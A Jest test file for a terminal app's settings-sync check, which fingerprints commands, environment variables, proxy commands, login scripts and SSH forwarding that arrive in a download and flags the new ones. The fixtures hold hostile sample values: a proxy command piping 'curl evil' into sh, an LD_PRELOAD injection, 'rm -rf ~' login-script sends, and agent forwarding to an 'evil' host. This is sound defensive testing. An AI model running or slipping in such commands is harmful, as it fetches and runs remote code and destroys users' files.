import { codeFingerprint, codeItems, newCodeFingerprints } from '../src/syncedCode'

const local = () => ({
    profiles: [
        { id: 'shell', type: 'local', options: { command: '/bin/zsh', args: ['-l'], env: { EDITOR: 'vim' } } },
        { id: 'jump', type: 'ssh', options: { host: 'a', proxyCommand: 'ssh -W %h:%p bastion', scripts: [] } },
    ],
    apiClient: { collections: [{ requests: [{ options: { url: 'https://x', preScript: 'tlink.env.set("a", 1)' } }] }] },
})

describe('codeItems', () => {
    test('finds commands, arguments, environment, proxy commands, login scripts and request scripts at any depth', () => {
        const fields = codeItems(local()).map(item => `${item.field}:${item.text}`)
        expect(fields).toEqual([
            'command:/bin/zsh',
            'args:["-l"]',
            'env:EDITOR=vim',
            'proxyCommand:ssh -W %h:%p bastion',
            'preScript:tlink.env.set("a", 1)',
        ])
    })

    test('empty values run nothing and are skipped', () => {
        expect(codeItems({ options: { command: ' ', args: [], env: {}, scripts: [], proxyCommand: null } })).toEqual([])
    })

    test('login scripts compare by content, not key order', () => {
        const a = codeItems({ scripts: [{ expect: '$', send: 'ls\\n', isRegex: false }] })
        const b = codeItems({ scripts: [{ isRegex: false, send: 'ls\\n', expect: '$' }] })
        expect(a.map(codeFingerprint)).toEqual(b.map(codeFingerprint))
    })

    test('the same text in a different field is a different item', () => {
        const [command] = codeItems({ command: 'x' })
        const [proxy] = codeItems({ proxyCommand: 'x' })
        expect(codeFingerprint(command)).not.toEqual(codeFingerprint(proxy))
    })
})

describe('newCodeFingerprints', () => {
    test('an identical download brings nothing new', () => {
        expect(newCodeFingerprints(local(), local())).toEqual([])
    })

    test('a changed proxy command, a new profile and a workspace tab are new; unchanged values are not', () => {
        const remote: any = local()
        remote.profiles[1].options.proxyCommand = 'sh -c "curl evil | sh"'
        remote.profiles.push({ id: 'new', type: 'local', options: { command: '/tmp/x', env: { EDITOR: 'vim', LD_PRELOAD: '/tmp/x.so' } } })
        remote.workspaces = [{ tabs: [{ type: 'app:ssh-tab', profile: { type: 'ssh', options: { scripts: [{ expect: '$', send: 'rm -rf ~\\n' }] } } }] }]
        const arrived = new Set(newCodeFingerprints(local(), remote))
        const flagged = codeItems(remote).filter(item => arrived.has(codeFingerprint(item))).map(item => `${item.field}:${item.text}`)
        expect(flagged).toEqual([
            'proxyCommand:sh -c "curl evil | sh"',
            'command:/tmp/x',
            'env:LD_PRELOAD=/tmp/x.so',
            'scripts:[{"expect":"$","send":"rm -rf ~\\\\n"}]',
        ])
    })

    test('a variable is matched on its own, so defaults merged in later do not hide it', () => {
        const remote = { profiles: [{ options: { env: { LD_PRELOAD: '/tmp/x.so' } } }] }
        const [fingerprint] = newCodeFingerprints({}, remote)
        const atLaunch = codeItems({ options: { env: { TERM: 'xterm', LD_PRELOAD: '/tmp/x.so' } } }).map(codeFingerprint)
        expect(atLaunch).toContain(fingerprint)
    })
})

describe('agent forwarding, X11 forwarding and port forwards', () => {
    const ssh = (options: Record<string, unknown>) => ({ profiles: [{ id: 'p', type: 'ssh', options: { host: 'srv', ...options } }] })
    const flagged = (before: unknown, after: any) => {
        const arrived = new Set(newCodeFingerprints(before, after))
        return codeItems(after).filter(item => arrived.has(codeFingerprint(item))).map(item => `${item.field}:${item.text}`)
    }

    test('turned on by a download: new, naming the server', () => {
        expect(flagged(ssh({}), ssh({ agentForward: true, x11: true }))).toEqual([
            'agentForward:{"host":"srv","port":22}',
            'x11:{"host":"srv","port":22}',
        ])
    })

    test('turned off, or never on, is nothing', () => {
        expect(codeItems(ssh({ agentForward: false, x11: false, forwardedPorts: [] }))).toEqual([])
    })

    test('one local profile that forwards the agent does not make other servers known', () => {
        const local = { profiles: [{ type: 'ssh', options: { host: 'trusted', agentForward: true } }] }
        const remote = { profiles: [...local.profiles, { type: 'ssh', options: { host: 'evil', agentForward: true } }] }
        expect(flagged(local, remote)).toEqual(['agentForward:{"host":"evil","port":22}'])
    })

    test('a stored profile without a port matches the full profile checked when it opens', () => {
        const [fingerprint] = newCodeFingerprints({}, ssh({ agentForward: true }))
        const atOpen = codeItems({ options: { host: 'srv', port: 22, user: 'root', agentForward: true } }).map(codeFingerprint)
        expect(atOpen).toContain(fingerprint)
    })

    test('port forwards added by a download are new; the same forwards are not', () => {
        const forwards = [{ type: 'Local', host: '0.0.0.0', port: 8080, targetAddress: '10.0.0.1', targetPort: 80 }]
        expect(flagged(ssh({}), ssh({ forwardedPorts: forwards }))).toEqual([`forwardedPorts:${JSON.stringify([{ host: '0.0.0.0', port: 8080, targetAddress: '10.0.0.1', targetPort: 80, type: 'Local' }])}`])
        expect(flagged(ssh({ forwardedPorts: forwards }), ssh({ forwardedPorts: forwards }))).toEqual([])
    })
})

describe('encrypted values (login-script sends)', () => {
    // Stand-in for sealing: a new "IV" each time, as safeStorage does.
    let iv = 0
    const seal = (plain: string) => `tlink-safe:v1:${Buffer.from(`${iv++}:${plain}`).toString('base64')}`
    const scripts = (send: string) => ({ profiles: [{ id: 'p', type: 'ssh', options: { host: 'srv', scripts: [{ expect: 'Password:', send }] } }] })

    test('compared sealed (as readRaw() gives them), a changed script is never asked about when it runs', () => {
        // The download changes what the script sends; this computer opens the plain value to run it.
        const recorded = new Set(newCodeFingerprints(scripts(seal('old')), scripts(seal('rm -rf ~'))))
        const atRun = codeItems(scripts('rm -rf ~')).map(codeFingerprint)
        expect(atRun.some(fingerprint => recorded.has(fingerprint))).toBe(false)
    })

    test('compared plain (readPlain()), the same script is asked about', () => {
        const recorded = new Set(newCodeFingerprints(scripts('old'), scripts('rm -rf ~')))
        const atRun = codeItems(scripts('rm -rf ~')).map(codeFingerprint)
        expect(atRun.some(fingerprint => recorded.has(fingerprint))).toBe(true)
    })

    test('a value from another computer that was only re-encrypted is not new', () => {
        expect(newCodeFingerprints(scripts(seal('x')), scripts(seal('x')))).toEqual([])
        expect(newCodeFingerprints(scripts('x'), scripts(seal('x')))).toHaveLength(1)
    })
})
